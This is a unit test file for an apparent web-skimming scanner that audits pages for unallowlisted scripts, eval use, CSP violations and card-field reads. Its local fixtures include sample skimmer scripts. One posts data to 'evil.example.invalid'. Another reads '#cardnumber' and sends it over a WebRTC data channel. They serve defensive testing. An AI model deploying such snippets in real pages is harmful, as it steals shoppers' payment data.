/**
 * Unit tests: pure helpers + rule evaluation against synthetic pages
 * served by a tiny in-test HTTP server (no external network).
 */
import { after, test } from "node:test";
import assert from "node:assert/strict";
import { createServer } from "node:http";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { runAudit } from "../dist/audit.js";
import { connectSrcAllows, extractScripts, parseCsp } from "../dist/fetch.js";
import {
  defaultConfig,
  hostMatches,
  loadConfig,
  scaffoldConfig,
} from "../dist/config.js";
import { diffInventories } from "../dist/diff.js";
import { findRule } from "../dist/rules.js";
import { exitForVerdict } from "../dist/audit.js";

// ---- tiny synthetic server -------------------------------------------------
const routes = new Map();
function page(html, csp) {
  return {
    status: 200,
    headers: {
      "content-type": "text/html",
      ...(csp ? { "content-security-policy": csp } : {}),
    },
    body: html,
  };
}
function script(body) {
  return { status: 200, headers: { "content-type": "text/javascript" }, body };
}
const TIGHT = "default-src 'self'; script-src 'self'; connect-src 'self'";
routes.set(
  "/clean",
  page(`<html><body><script src="/s/clean.js"></script></body></html>`, TIGHT),
);
routes.set("/s/clean.js", script(`console.log("clean");`));
routes.set(
  "/third-party",
  page(
    `<html><body><script src="http://localhost:1/s/tp.js"></script><script src="/s/clean.js"></script></body></html>`,
    TIGHT,
  ),
);
routes.set(
  "/eval",
  page(`<html><body><script src="/s/eval.js"></script></body></html>`, TIGHT),
);
routes.set("/s/eval.js", script(`var x = eval("1+1");`));
routes.set(
  "/chunk-sha",
  page(`<html><body><script src="/s/chunk.js"></script></body></html>`, TIGHT),
);
routes.set(
  "/s/chunk.js",
  script(
    `fetch("/x").then(r => r.arrayBuffer()).then(b => { var c = b.slice(0, 8); crypto.subtle.digest("SHA-256", c); });`,
  ),
);
routes.set(
  "/exfil",
  page(`<html><body><script src="/s/exfil.js"></script></body></html>`, TIGHT),
);
routes.set(
  "/s/exfil.js",
  script(
    `fetch("https://evil.example.invalid/collect", { method: "POST", body: "x" });`,
  ),
);
routes.set(
  "/exfil-ok",
  page(
    `<html><body><script src="/s/exfil-ok.js"></script></body></html>`,
    "default-src 'self'; connect-src 'self' https://api.example.invalid",
  ),
);
routes.set(
  "/s/exfil-ok.js",
  script(
    `fetch("https://api.example.invalid/collect", { method: "POST", body: "x" });`,
  ),
);
routes.set(
  "/no-csp",
  page(`<html><body><script src="/s/clean.js"></script></body></html>`, null),
);
routes.set(
  "/wide-csp",
  page(
    `<html><body><script src="/s/clean.js"></script></body></html>`,
    "default-src 'self'; connect-src *",
  ),
);
routes.set(
  "/card-read",
  page(`<html><body><script src="/s/card.js"></script></body></html>`, TIGHT),
);
routes.set(
  "/s/card.js",
  script(`var n = document.querySelector('#cardnumber').value;`),
);
routes.set(
  "/card-read-provider",
  page(`<html><body><script src="/s/card.js"></script></body></html>`, TIGHT),
);
routes.set(
  "/webrtc-alone",
  page(`<html><body><script src="/s/rtc.js"></script></body></html>`, TIGHT),
);
routes.set(
  "/s/rtc.js",
  script(
    `var pc = new RTCPeerConnection(); navigator.mediaDevices.getUserMedia({video:true});`,
  ),
);
routes.set(
  "/webrtc-card",
  page(
    `<html><body><script src="/s/rtccard.js"></script></body></html>`,
    TIGHT,
  ),
);
routes.set(
  "/s/rtccard.js",
  script(
    `var pc = new RTCPeerConnection(); var ch = pc.createDataChannel("x"); var n = document.querySelector('#cardnumber').value; ch.send(n);`,
  ),
);
routes.set(
  "/pinned-ok",
  page(`<html><body><script src="/s/pinned.js"></script></body></html>`, TIGHT),
);
routes.set("/s/pinned.js", script(`console.log("pinned v1");`));

const server = createServer((req, res) => {
  const route = routes.get(req.url ?? "");
  if (!route) {
    res.writeHead(404);
    res.end("not found");
    return;
  }
  res.writeHead(route.status, route.headers);
  res.end(route.body);
});
await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
const BASE = `http://127.0.0.1:${server.address().port}`;

async function audit(path, config = defaultConfig()) {
  return runAudit(`${BASE}${path}`, { uaKind: "desktop", config });
}

function rule(result, id) {
  const r = result.rules.find((x) => x.id === id);
  assert.ok(r, `rule ${id} present`);
  return r;
}

test("parseCsp: parses connect-src and detects wide values", () => {
  const tight = parseCsp(
    "default-src 'self'; connect-src 'self' https://api.example.com",
  );
  assert.equal(tight.present, true);
  assert.deepEqual(tight.connectSrc, ["'self'", "https://api.example.com"]);
  assert.equal(tight.connectSrcWide, false);
  assert.equal(parseCsp("connect-src *").connectSrcWide, true);
  assert.equal(parseCsp("connect-src https:").connectSrcWide, true);
  assert.equal(parseCsp(null).present, false);
});

test("connectSrcAllows: self, wildcard subdomain, exact host, star", () => {
  assert.equal(
    connectSrcAllows(["'self'"], "shop.example.com", "shop.example.com"),
    true,
  );
  assert.equal(
    connectSrcAllows(["'self'"], "evil.example.com", "shop.example.com"),
    false,
  );
  assert.equal(
    connectSrcAllows(["*.example.com"], "api.example.com", "shop.example.com"),
    true,
  );
  assert.equal(
    connectSrcAllows(
      ["api.example.com"],
      "api.example.com",
      "shop.example.com",
    ),
    true,
  );
  assert.equal(
    connectSrcAllows(["*"], "anything.example.invalid", "shop.example.com"),
    true,
  );
  assert.equal(
    connectSrcAllows(
      ["https:"],
      "anything.example.invalid",
      "shop.example.com",
    ),
    true,
  );
});

test("hostMatches: exact and wildcard allowlist entries", () => {
  assert.equal(hostMatches("js.stripe.com", ["js.stripe.com"]), true);
  assert.equal(hostMatches("api.stripe.com", ["*.stripe.com"]), true);
  assert.equal(hostMatches("stripe.com", ["*.stripe.com"]), false);
  assert.equal(hostMatches("localhost:18124", ["localhost"]), true);
  assert.equal(hostMatches("evil.example.com", ["js.stripe.com"]), false);
});

test("extractScripts: external, inline, and iframe inventory", () => {
  const html = `<script src="/a.js"></script><script>var x = 1;</script><iframe src="/frame.html"></iframe><script src="https://cdn.example.com/b.js"></script>`;
  const found = extractScripts(html, "http://127.0.0.1:9/page");
  assert.equal(found.filter((f) => f.kind === "external").length, 2);
  assert.equal(found.filter((f) => f.kind === "inline").length, 1);
  assert.equal(found.filter((f) => f.kind === "frame").length, 1);
  assert.equal(
    found.find((f) => f.url.includes("cdn.example.com"))?.kind,
    "external",
  );
});

test("loadConfig: defaults when no file exists; scaffold writes known providers", () => {
  const dir = mkdtempSync(join(tmpdir(), "skimscan-unit-"));
  const { config, source } = loadConfig(join(dir, "missing.json"));
  assert.deepEqual(config.allowlistHosts, []);
  assert.match(source, /defaults/);
  const scaffold = scaffoldConfig();
  assert.ok(scaffold.paymentProviders.includes("js.stripe.com"));
  assert.deepEqual(scaffold.pinnedScripts, {});
  writeFileSync(
    join(dir, "skimscan.config.json"),
    JSON.stringify({
      version: 1,
      allowlistHosts: ["a.example.com"],
      paymentProviders: [],
      pinnedScripts: {},
    }),
  );
  const loaded = loadConfig(join(dir, "skimscan.config.json"));
  assert.deepEqual(loaded.config.allowlistHosts, ["a.example.com"]);
});

test("findRule: all seven rules exist with severity", () => {
  for (const id of ["S1", "S2", "S3", "S4", "S5", "S6", "S7"]) {
    const r = findRule(id);
    assert.ok(r, id);
    assert.ok(["HIGH", "MEDIUM"].includes(r.severity));
  }
  assert.equal(findRule("S9"), undefined);
});

test("exitForVerdict: CLEAN 0, REVIEW/BLOCKED 1", () => {
  assert.equal(exitForVerdict("CLEAN"), 0);
  assert.equal(exitForVerdict("REVIEW"), 1);
  assert.equal(exitForVerdict("BLOCKED"), 1);
});

test("clean page: CLEAN, all rules PASS or SKIP", async () => {
  const r = await audit("/clean");
  assert.equal(r.verdict, "CLEAN");
  assert.equal(rule(r, "S1").status, "PASS");
  assert.equal(rule(r, "S2").status, "PASS");
  assert.equal(rule(r, "S3").status, "PASS");
  assert.equal(rule(r, "S4").status, "PASS");
  assert.equal(rule(r, "S7").status, "PASS");
  assert.equal(rule(r, "S6").status, "SKIP");
});

test("S1: third-party script not in the allowlist fails", async () => {
  const r = await audit("/third-party");
  assert.equal(r.verdict, "BLOCKED");
  assert.equal(rule(r, "S1").status, "FAIL");
  assert.match(rule(r, "S1").evidence.join(" "), /localhost/);
});

test("S1: allowlisting the host clears the failure", async () => {
  const config = defaultConfig();
  config.allowlistHosts = ["localhost"];
  const r = await audit("/third-party", config);
  assert.equal(rule(r, "S1").status, "PASS");
});

test("S3: eval fails; chunk + SHA-256 fails", async () => {
  const r1 = await audit("/eval");
  assert.equal(rule(r1, "S3").status, "FAIL");
  assert.equal(r1.verdict, "BLOCKED");
  const r2 = await audit("/chunk-sha");
  assert.equal(rule(r2, "S3").status, "FAIL");
});

test("S4: fetch to a host outside connect-src fails; allowed host passes", async () => {
  const r1 = await audit("/exfil");
  assert.equal(rule(r1, "S4").status, "FAIL");
  assert.match(rule(r1, "S4").evidence.join(" "), /evil\.example\.invalid/);
  const r2 = await audit("/exfil-ok");
  assert.equal(rule(r2, "S4").status, "PASS");
});

test("S4 is SKIP and S7 FAIL when the page has no CSP", async () => {
  const r = await audit("/no-csp");
  assert.equal(rule(r, "S4").status, "SKIP");
  assert.equal(rule(r, "S7").status, "FAIL");
  assert.equal(r.verdict, "REVIEW");
});

test("S7: connect-src * fails (MEDIUM, REVIEW)", async () => {
  const r = await audit("/wide-csp");
  assert.equal(rule(r, "S7").status, "FAIL");
  assert.equal(r.verdict, "REVIEW");
});

test("S5: first-party card-field read fails; provider script is exempt", async () => {
  const r1 = await audit("/card-read");
  assert.equal(rule(r1, "S5").status, "FAIL");
  assert.equal(r1.verdict, "REVIEW");
  const config = defaultConfig();
  config.paymentProviders = ["127.0.0.1"];
  const r2 = await audit("/card-read-provider", config);
  assert.equal(rule(r2, "S5").status, "PASS");
});

test("S2: WebRTC alone passes (support-chat negative case)", async () => {
  const r = await audit("/webrtc-alone");
  assert.equal(rule(r, "S2").status, "PASS");
  assert.equal(r.verdict, "CLEAN");
});

test("S2: WebRTC with a card-field read fails", async () => {
  const r = await audit("/webrtc-card");
  assert.equal(rule(r, "S2").status, "FAIL");
  assert.equal(rule(r, "S5").status, "FAIL");
  assert.equal(r.verdict, "BLOCKED");
});

test("S6: pinned script matching its hash passes; changed hash fails", async () => {
  const { sha256Hex } = await import("../dist/fetch.js");
  const good = defaultConfig();
  good.pinnedScripts = {
    [`${BASE}/s/pinned.js`]: `sha256:${sha256Hex('console.log("pinned v1");')}`,
  };
  const r1 = await audit("/pinned-ok", good);
  assert.equal(rule(r1, "S6").status, "PASS");
  const bad = defaultConfig();
  bad.pinnedScripts = {
    [`${BASE}/s/pinned.js`]:
      "sha256:0000000000000000000000000000000000000000000000000000000000000000",
  };
  const r2 = await audit("/pinned-ok", bad);
  assert.equal(rule(r2, "S6").status, "FAIL");
  assert.equal(r2.verdict, "BLOCKED");
});

test("diffInventories: new unallowlisted script and changed hash fail the gate", () => {
  const base = {
    url: "http://127.0.0.1:9/checkout",
    scripts: [
      {
        kind: "external",
        url: "http://127.0.0.1:9/a.js",
        host: "127.0.0.1:9",
        sha256: "aa",
        bytes: 1,
        fetched: true,
      },
    ],
  };
  const same = JSON.parse(JSON.stringify(base));
  const d0 = diffInventories(base, same, defaultConfig());
  assert.equal(d0.exitCode, 0);
  const added = JSON.parse(JSON.stringify(base));
  added.scripts.push({
    kind: "external",
    url: "http://evil.example.invalid/b.js",
    host: "evil.example.invalid",
    sha256: "bb",
    bytes: 1,
    fetched: true,
  });
  const d1 = diffInventories(base, added, defaultConfig());
  assert.equal(d1.exitCode, 1);
  assert.deepEqual(d1.newUnallowlisted, ["http://evil.example.invalid/b.js"]);
  const changed = JSON.parse(JSON.stringify(base));
  changed.scripts[0].sha256 = "cc";
  const d2 = diffInventories(base, changed, defaultConfig());
  assert.equal(d2.exitCode, 1);
  assert.deepEqual(d2.changed, ["http://127.0.0.1:9/a.js"]);
  const allowed = JSON.parse(JSON.stringify(base));
  allowed.scripts.push({
    kind: "external",
    url: "http://js.stripe.com/c.js",
    host: "js.stripe.com",
    sha256: "dd",
    bytes: 1,
    fetched: true,
  });
  const cfg = defaultConfig();
  cfg.allowlistHosts = ["js.stripe.com"];
  const d3 = diffInventories(base, allowed, cfg);
  assert.equal(d3.exitCode, 0);
});

test("audit records script inventory with hashes", async () => {
  const r = await audit("/clean");
  assert.equal(r.scripts.length, 1);
  assert.equal(r.scripts[0].kind, "external");
  assert.match(r.scripts[0].sha256, /^[0-9a-f]{64}$/);
  assert.equal(r.userAgentKind, "desktop");
});

after(() => server.close());
